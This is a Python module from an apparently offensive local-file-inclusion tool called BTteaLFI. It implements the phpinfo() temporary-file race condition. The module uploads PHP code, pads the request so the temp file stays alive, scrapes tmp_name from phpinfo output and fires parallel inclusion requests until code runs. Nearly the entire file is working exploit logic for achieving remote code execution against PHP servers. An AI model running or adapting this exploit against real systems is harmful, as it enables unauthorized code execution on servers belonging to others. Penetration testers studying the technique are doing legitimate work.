# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import re
import socket
import threading
from lib.techniques.base import BaseTechnique, Finding
from lib.target import ParsedURL
from lib.http_client import SSL_CONTEXT
from lib.logger import random_string


class RaceConditionTechnique(BaseTechnique):
    """Race condition attacks that leverage LFI for code execution.

    Requires ``--phpinfo`` to be set with the URL of a phpinfo() page.

    **phpinfo() temp file race**: upload a PHP payload to the phpinfo
    page; phpinfo reveals the temp file path in ``$_FILES``.  The
    target file is placed first in the multipart body so its
    ``tmp_name`` appears early in the response, then many dummy file
    uploads follow to keep the script alive while we race to include
    the temp file via LFI.
    """

    technique_id = 'RC'
    technique_name = 'race condition'

    DUMMY_FILES = 30
    DUMMY_SIZE = 5000
    HEADER_PADDING = 5000
    MAX_ATTEMPTS = 400
    LFI_THREADS = 15

    def test(self, parts, injection_index, http_method, param_label=None):
        param_name = param_label or f'#{injection_index + 1}*'

        if not self.config.phpinfo:
            return None

        if self.config.backend_app not in ('php', 'all'):
            return None

        phpinfo_resp = self._fetch_phpinfo()
        if not phpinfo_resp:
            self.logger.warning(
                f"cannot access phpinfo URL '{self.config.phpinfo}', "
                f"skipping race condition tests")
            return None

        self.logger.info("phpinfo URL verified, starting race condition tests")

        msg = "testing phpinfo() LFI race condition"
        if not self._should_skip(msg):
            self.logger.info(msg)
            result = self._test_phpinfo_race(
                parts, injection_index, http_method, param_name)
            if result == 'Q':
                return 'Q'
            if isinstance(result, Finding):
                return result

        return None

    # ------------------------------------------------------------------
    # phpinfo race condition
    # ------------------------------------------------------------------
    def _test_phpinfo_race(self, parts, idx, http_method, param_name):
        cfg = self.config
        marker = random_string()
        php_code = f'<?php echo "{marker}"; ?>'

        parsed = ParsedURL(cfg.phpinfo)
        boundary = f'BTteaLFI{random_string()}'
        body = self._build_phpinfo_multipart(boundary, php_code)
        body_bytes = body.encode()

        uri = parsed.uri
        query = parsed.query or ''
        if query:
            uri += '?' + query
        pad = 'A' * self.HEADER_PADDING

        cookie_line = f'PHPSESSID=bttealfi; pad={pad}'
        if cfg.target.cookie:
            cookie_line = f'{cfg.target.cookie}; {cookie_line}'

        headers = (
            f"POST {uri}{'&' if query else '?'}pad={pad} HTTP/1.1\r\n"
            f"Host: {parsed.netloc}\r\n"
            f"Cookie: {cookie_line}\r\n"
            f"Accept: {pad}\r\n"
            f"Accept-Language: {pad}\r\n"
            f"User-Agent: {pad}\r\n"
            f"Pragma: {pad}\r\n"
            f"Content-Type: multipart/form-data; boundary={boundary}\r\n"
            f"Content-Length: {len(body_bytes)}\r\n"
            f"Connection: close\r\n"
            f"\r\n"
        )
        req_bytes = headers.encode() + body_bytes

        max_attempts = self.config.race_count

        for attempt in range(1, max_attempts + 1):
            if attempt % 50 == 0:
                self.logger.debug(
                    f"phpinfo race: {attempt}/{max_attempts} attempts...")

            result = self._phpinfo_race_attempt(
                parsed, req_bytes, parts, idx,
                http_method, param_name, marker)
            if result == 'Q':
                return 'Q'
            if isinstance(result, Finding):
                self.logger.info(
                    f"{http_method} parameter '{param_name}' is vulnerable to "
                    f"phpinfo() LFI race condition — remote code execution "
                    f"achieved via temp file inclusion! "
                    f"(won on attempt {attempt})", bold=True)
                return result

        self.logger.info(
            f"phpinfo race condition: failed to win the race "
            f"in {max_attempts} attempts")
        return None

    def _phpinfo_race_attempt(self, parsed, req_bytes, parts, idx,
                               http_method, param_name, marker):
        try:
            conn = socket.create_connection(
                (parsed.domain, parsed.port),
                timeout=self.config.timeout)
            if parsed.protocol == 'https':
                conn = SSL_CONTEXT.wrap_socket(
                    conn, server_hostname=parsed.domain)
        except (OSError, socket.timeout):
            return None

        try:
            conn.sendall(req_bytes)

            # Read response chunks until we find tmp_name.
            # The target file is first in the multipart, so its
            # $_FILES entry appears early.  Many dummy files follow,
            # keeping the phpinfo script alive while we race.
            data = b''
            tmp_name = None
            while True:
                try:
                    chunk = conn.recv(8192)
                except (socket.timeout, OSError):
                    break
                if not chunk:
                    break
                data += chunk

                tmp_name = self._find_tmp_name(data)
                if tmp_name:
                    # STOP reading — TCP back-pressure keeps
                    # the phpinfo script blocked on output,
                    # which keeps the temp file alive.
                    break

            if not tmp_name:
                return None

            self.logger.debug(f"found tmp_name: {tmp_name}")

            # Fire multiple parallel LFI requests to maximise
            # the chance of hitting the race window.
            return self._parallel_lfi(
                tmp_name, parts, idx, http_method,
                param_name, marker, self.LFI_THREADS,
                'phpinfo race condition')
        except KeyboardInterrupt:
            return 'Q'
        finally:
            # Closing the phpinfo connection lets PHP clean up
            # the temp file — but we already fired LFI above.
            conn.close()

    # ------------------------------------------------------------------
    # Parallel LFI helper
    # ------------------------------------------------------------------
    def _parallel_lfi(self, payload, parts, idx, http_method,
                      param_name, marker, thread_count, technique_type,
                      extra=None):
        """Fire *thread_count* LFI requests in parallel.

        Returns a Finding if any thread sees the marker, 'Q' on
        keyboard interrupt, or None on failure.
        """
        found = threading.Event()
        result_holder = [None]
        quit_flag = threading.Event()

        def lfi_worker():
            if found.is_set() or quit_flag.is_set():
                return
            try:
                resp, _ = self._inject_payload(
                    payload, idx, parts, http_method)
                if resp == 'Q':
                    quit_flag.set()
                    return
                if resp and resp != '' and marker in resp.body:
                    result_holder[0] = Finding(
                        http_method=http_method,
                        param_name=param_name,
                        technique_type=technique_type,
                        payload=payload,
                        move=0,
                        extra=extra,
                    )
                    found.set()
            except Exception:
                pass

        threads = []
        for _ in range(thread_count):
            t = threading.Thread(target=lfi_worker, daemon=True)
            t.start()
            threads.append(t)

        for t in threads:
            t.join(timeout=self.config.timeout + 2)

        if quit_flag.is_set():
            return 'Q'
        if found.is_set():
            return result_holder[0]
        return None

    # ------------------------------------------------------------------
    # Helpers
    # ------------------------------------------------------------------
    def _fetch_phpinfo(self):
        parsed = ParsedURL(self.config.phpinfo)
        uri = parsed.uri
        if parsed.query:
            uri += '?' + parsed.query

        req = (
            f"GET {uri} HTTP/1.1\r\n"
            f"Host: {parsed.netloc}\r\n"
            f"Connection: close\r\n"
            f"\r\n"
        )
        try:
            conn = socket.create_connection(
                (parsed.domain, parsed.port),
                timeout=self.config.timeout)
            if parsed.protocol == 'https':
                conn = SSL_CONTEXT.wrap_socket(
                    conn, server_hostname=parsed.domain)
            try:
                conn.sendall(req.encode())
                data = b''
                while True:
                    chunk = conn.recv(8192)
                    if not chunk:
                        break
                    data += chunk
            finally:
                conn.close()

            text = data.decode(errors='replace')
            if ('phpinfo()' in text or 'PHP Version' in text
                    or 'PHP License' in text):
                return text
            self.logger.debug(
                "response does not appear to be phpinfo output")
            return None
        except (OSError, socket.timeout):
            return None

    def _find_tmp_name(self, data):
        text = data.decode(errors='replace')
        # HTML table: <td ...>tmp_name </td><td ...>/tmp/phpXXXXXX </td>
        match = re.search(
            r'tmp_name\s*</td>\s*<td[^>]*>\s*(\S+)\s*</td>', text)
        if match:
            return match.group(1)
        # HTML entity format (phpinfo plain-text in HTML)
        match = re.search(
            r'\[tmp_name\]\s*=&gt;\s*(\S+)', text)
        if match:
            return match.group(1)
        # Plain text format
        match = re.search(
            r'\[tmp_name\]\s*=>\s*(\S+)', text)
        if match:
            return match.group(1)
        return None

    def _extract_phpinfo_value(self, phpinfo_text, directive):
        """Extract a PHP directive value from phpinfo HTML or text.

        phpinfo shows two columns: Local Value and Master Value.
        We prefer the Local Value (first match).
        """
        escaped = re.escape(directive)

        # HTML table format (Local Value is the first <td> after the
        # directive name cell):
        # <td class="e">directive </td><td class="v">value </td>
        match = re.search(
            escaped + r'\s*</td>\s*<td[^>]*>([^<]*)</td>',
            phpinfo_text)
        if match:
            val = match.group(1).strip()
            if val and val not in ('no value', ''):
                return val

        # Plain text format: directive => local_value => master_value
        match = re.search(
            escaped + r'\s+=>\s+(\S+)', phpinfo_text)
        if match:
            val = match.group(1).strip()
            if val and val not in ('no', 'no value'):
                return val

        return None

    def _build_phpinfo_multipart(self, boundary, php_code):
        """Build multipart body for the phpinfo upload.

        The target PHP file is placed FIRST so its ``$_FILES`` entry
        (including ``tmp_name``) appears early in the phpinfo output.
        Many dummy file uploads follow — phpinfo has to render every
        ``$_FILES`` entry, which keeps the script executing (and the
        temp file alive) while we race to include it.
        """
        parts = []

        # Target file — appears first in $_FILES output
        parts.append(
            f'--{boundary}\r\n'
            f'Content-Disposition: form-data; name="file"; '
            f'filename="payload.php"\r\n'
            f'Content-Type: application/octet-stream\r\n'
            f'\r\n'
            f'{php_code}\r\n'
        )

        # Dummy file uploads — phpinfo renders each one's name, type,
        # tmp_name, error, size in the $_FILES table, keeping the
        # script alive AFTER our target's tmp_name is already output.
        for i in range(self.DUMMY_FILES):
            junk = 'P' * self.DUMMY_SIZE
            parts.append(
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="pad_{i}"; '
                f'filename="pad_{i}.bin"\r\n'
                f'Content-Type: application/octet-stream\r\n'
                f'\r\n'
                f'{junk}\r\n'
            )

        parts.append(f'--{boundary}--\r\n')
        return ''.join(parts)

